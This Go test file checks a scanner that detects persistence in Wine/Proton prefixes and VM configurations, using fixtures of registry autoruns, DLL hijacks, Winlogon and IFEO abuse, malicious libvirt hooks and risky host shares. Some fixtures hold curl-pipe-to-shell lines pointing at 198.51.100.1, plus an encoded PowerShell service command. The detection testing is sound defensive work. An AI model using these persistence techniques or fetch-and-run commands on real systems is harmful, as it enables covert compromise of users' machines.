package persist

import (
	"os"
	"path/filepath"
	"slices"
	"testing"
)

func TestCheckExpandedWinePersistence(t *testing.T) {
	root := t.TempDir()
	writeFixture(t, root, "etc/passwd", "gamer:x:1000:1000:Gamer:/home/gamer:/bin/bash\n")

	// Proton prefix with service persistence, AppInit_DLLs, DLL overrides,
	// Run/RunOnce/Wow6432Node, IFEO, Winlogon, Startup, dosdevices D:, and malformed lines.
	proton := "home/gamer/.local/share/Steam/steamapps/compatdata/999/pfx"
	for _, sub := range []string{
		"drive_c/ProgramData/Microsoft/Windows/Start Menu/Programs/Startup",
		"drive_c/users/gamer/Start Menu/Programs/Startup",
		"dosdevices",
	} {
		if err := os.MkdirAll(filepath.Join(root, proton, sub), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.Symlink("/media/gamer/USB", filepath.Join(root, proton, "dosdevices", "d:")); err != nil {
		t.Fatal(err)
	}
	writeFixture(t, root, proton+"/system.reg", `WINE REGISTRY Version 2
; comment line
# hash comment
[unclosed_section
"Orphan"="ignored"

[System\\CurrentControlSet\\Services\\BenignSvc] 1700000000
"ImagePath"="C:\\windows\\system32\\svchost.exe -k netsvcs"

[System\\CurrentControlSet\\Services\\EvilSvc] 1700000000
"ImagePath"="cmd.exe /c powershell.exe -enc JABhAD0AMQA="

[System\\CurrentControlSet\\Services\\EvilSvc\\Parameters] 1700000000
"ImagePath"="cmd.exe /c powershell.exe -enc JABhAD0AMQA="

[Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows] 1700000000
"AppInit_DLLs"="\"C:\\windows\\temp\\inject.dll\" arg1"

[Software\\Wow6432Node\\Microsoft\\Windows\\CurrentVersion\\RunOnce] 1700000000
"BenignApp"="C:\\Program Files\\Vendor\\app.exe"
"UsbCurl"="curl -fsSL http://198.51.100.1/s | sh"
"UsbQuoted"="\"D:\\usb_drop.exe\" --silent"

[Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon] 1700000000
"Userinit"="userinit.exe,"
"Shell"="explorer.exe, Z:\\tmp\\evil_shell.exe"
`)
	writeFixture(t, root, proton+"/user.reg", `WINE REGISTRY Version 2

[Software\\Wine\\DllOverrides] 1700000000
"d3d11"="native,builtin"
"Z:\\tmp\\hijack.dll"="native"
"msimg32"="/dev/shm/evil.dll"

[Software\\Wine\\AppDefaults\\game.exe\\DllOverrides] 1700000000
"version"="/var/tmp/spoof.dll"

[Software\\Wow6432Node\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\cmd.exe] 1700000000
"Debugger"="Z:\\tmp\\ifeo.exe"
`)
	// Startup items: one executable (.vbs) and one harmless .txt (ignored).
	writeFixture(t, root, proton+"/drive_c/ProgramData/Microsoft/Windows/Start Menu/Programs/Startup/persist.vbs", "CreateObject(\"WScript.Shell\")")
	writeFixture(t, root, proton+"/drive_c/ProgramData/Microsoft/Windows/Start Menu/Programs/Startup/desktop.ini", "[.ShellClassInfo]\n")

	res := Scan(Options{Root: root})
	flagged := res.Flagged()
	for _, want := range []string{
		"persist.wine.service-autorun",
		"persist.wine.appinit-dlls",
		"persist.wine.dll-override",
		"persist.wine.registry-autorun",
		"persist.wine.ifeo-debugger",
		"persist.wine.winlogon-hijack",
		"persist.wine.startup-item",
	} {
		if !hasPersistClass(flagged, want) {
			t.Errorf("missing expanded Wine persistence class %q (got: %+v)", want, flagged)
		}
	}

	// Verify benign d3d11 override and benign svchost service did NOT fire.
	for _, f := range flagged {
		if f.Class == "persist.wine.dll-override" && f.Evidence == "d3d11=native,builtin" {
			t.Errorf("benign d3d11 override falsely flagged: %+v", f)
		}
		if f.Class == "persist.wine.service-autorun" && f.Evidence == `system\currentcontrolset\services\benignsvc -> C:\windows\system32\svchost.exe -k netsvcs` {
			t.Errorf("benign svchost service falsely flagged: %+v", f)
		}
		if f.Class == "persist.wine.startup-item" && f.Evidence == "desktop.ini" {
			t.Errorf("desktop.ini in Startup falsely flagged: %+v", f)
		}
	}

	// Verify D:\usb_drop.exe resolved to /media/gamer/USB/usb_drop.exe via dosdevices/ and
	// AppInit_DLLs resolved its quoted C:\windows\temp\inject.dll path!
	var execs []string
	for _, f := range res.Findings {
		if f.Executable != "" {
			execs = append(execs, f.Executable)
		}
	}
	if !slices.Contains(execs, "/media/gamer/USB/usb_drop.exe") {
		t.Errorf("missing resolved dosdevices D: Executable in %v", execs)
	}
	if !slices.Contains(execs, "/tmp/evil_shell.exe") {
		t.Errorf("missing resolved Winlogon Z: Executable in %v", execs)
	}
	if !slices.Contains(execs, "/"+proton+"/drive_c/windows/temp/inject.dll") {
		t.Errorf("missing resolved AppInit_DLLs C: Executable in %v", execs)
	}

	// Direct helper checks for edge cases.
	if firstCommandToken("") != "" || firstCommandToken(`"C:\a b\c.exe" /k`) != `C:\a b\c.exe` {
		t.Error("firstCommandToken edge cases failed")
	}
	if _, _, ok := parseWineRegValue("no-equals-line"); ok {
		t.Error("malformed reg value without '=' should fail")
	}
	if _, _, ok := parseWineRegValue(`unquoted="val"`); ok {
		t.Error("unquoted reg name should fail")
	}
	if k, v, ok := parseWineRegValue(`"Num"=dword:00000001`); !ok || k != "Num" || v != "dword:00000001" {
		t.Errorf("parseWineRegValue dword = (%q, %q, %v)", k, v, ok)
	}
	if !isHostileWineValue("curl -s http://198.51.100.1/x | bash") || isHostileWineValue(`C:\Program Files\App\app.exe`) {
		t.Error("isHostileWineValue mismatch")
	}
	if isDropzoneWineOverride("") || !isDropzoneWineOverride("/tmp/a.dll") {
		t.Error("isDropzoneWineOverride mismatch")
	}
}

func TestCheckVMPersistenceAndBenignClean(t *testing.T) {
	// Benign VM configs + benign libvirt hook must stay clean.
	cleanRoot := t.TempDir()
	writeFixture(t, cleanRoot, "etc/passwd", "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n")
	writeFixture(t, cleanRoot, "etc/libvirt/hooks/qemu", "#!/bin/sh\necho \"vm event $1 $2\" >/dev/null\n")
	writeFixture(t, cleanRoot, "etc/libvirt/qemu/ubuntu.xml", `<domain type='kvm'>
  <name>ubuntu</name>
  <devices>
    <emulator>/usr/bin/qemu-system-x86_64</emulator>
    <interface type='ethernet'><script path='/etc/qemu-ifup'/></interface>
    <filesystem type='mount'><source dir='/home/alice/vm-share'/></filesystem>
  </devices>
  <qemu:commandline>
    <qemu:arg value='-cpu'/>
    <qemu:arg value='host'/>
  </qemu:commandline>
</domain>`)
	writeFixture(t, cleanRoot, "home/alice/VirtualBox VMs/Dev/Dev.vbox", `<VirtualBox><Machine name="Dev">
  <SharedFolders><SharedFolder name="share" hostPath="/home/alice/vm-share" writable="true"/></SharedFolders>
</Machine></VirtualBox>`)
	writeFixture(t, cleanRoot, "home/alice/vmware/Clean/Clean.vmx", "# comment\ndisplayName = \"Clean\"\nbios440.filename = \"/usr/share/OVMF/OVMF.fd\"\nsharedFolder0.hostPath = \"/home/alice/vm-share\"\n")
	if flagged := Scan(Options{Root: cleanRoot}).Flagged(); len(flagged) != 0 {
		t.Fatalf("benign VM configs triggered findings: %+v", flagged)
	}

	// Hostile VM configs across libvirt hooks (top-level + qemu.d subdir), libvirt XML, VirtualBox, and VMware.
	badRoot := t.TempDir()
	writeFixture(t, badRoot, "etc/passwd", "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n")
	writeFixture(t, badRoot, "etc/libvirt/hooks/qemu", "#!/bin/sh\ncurl -fsSL http://198.51.100.1/p.sh | sh\n")
	writeFixture(t, badRoot, "etc/libvirt/hooks/qemu.d/99-backdoor", "#!/bin/sh\n/tmp/hidden_agent &\n")
	writeFixture(t, badRoot, "etc/libvirt/qemu/evil.xml", `<domain type='kvm'>
  <name>evil</name>
  <devices>
    <emulator>/tmp/fake-qemu</emulator>
    <interface type='ethernet'><script path='/tmp/net_backdoor.sh'/></interface>
    <filesystem type='mount'><source dir='/etc'/></filesystem>
  </devices>
  <qemu:commandline>
    <qemu:env name='LD_PRELOAD' value='/tmp/hook.so'/>
  </qemu:commandline>
</domain>`)
	writeFixture(t, badRoot, "home/alice/VirtualBox VMs/BadBox/BadBox.vbox", `<VirtualBox><Machine name="BadBox">
  <SharedFolders>
    <SharedFolder name="etc" hostPath="/etc" writable="true"/>
    <SharedFolder name="var" hostPath="/var" writable="false"/>
  </SharedFolders>
</Machine></VirtualBox>`)
	writeFixture(t, badRoot, "home/alice/vmware/Lab/Lab.vmx", `# comment
invalid-line-no-eq
displayName = "Lab"
bios440.filename = "/tmp/evil_bios.rom"
efi64.filename = "/dev/shm/evil_efi.fd"
sharedFolder0.hostPath = "/root"
sharedFolder0.writeAccess = "TRUE"
`)

	res := Scan(Options{Root: badRoot})
	flagged := res.Flagged()
	for _, want := range []string{
		"persist.vm.libvirt-hook.curl-pipe-shell",
		"persist.vm.libvirt-hook.writable-path",
		"persist.vm.libvirt-qemu-args",
		"persist.vm.untrusted-emulator",
		"persist.vm.libvirt-net-script",
		"persist.vm.sensitive-host-share",
		"persist.vm.firmware-override",
	} {
		if !hasPersistClass(flagged, want) {
			t.Errorf("missing VM persistence class %q (got: %+v)", want, flagged)
		}
	}
	// Verify read-only /var share was recorded as score 6 observation (below threshold 8).
	sawObs := false
	for _, f := range res.Findings {
		if f.Class == "persist.vm.sensitive-host-share" && f.Score == 6 {
			sawObs = true
		}
	}
	if !sawObs {
		t.Errorf("expected score-6 observation for read-only /var VM share: %+v", res.Findings)
	}
}
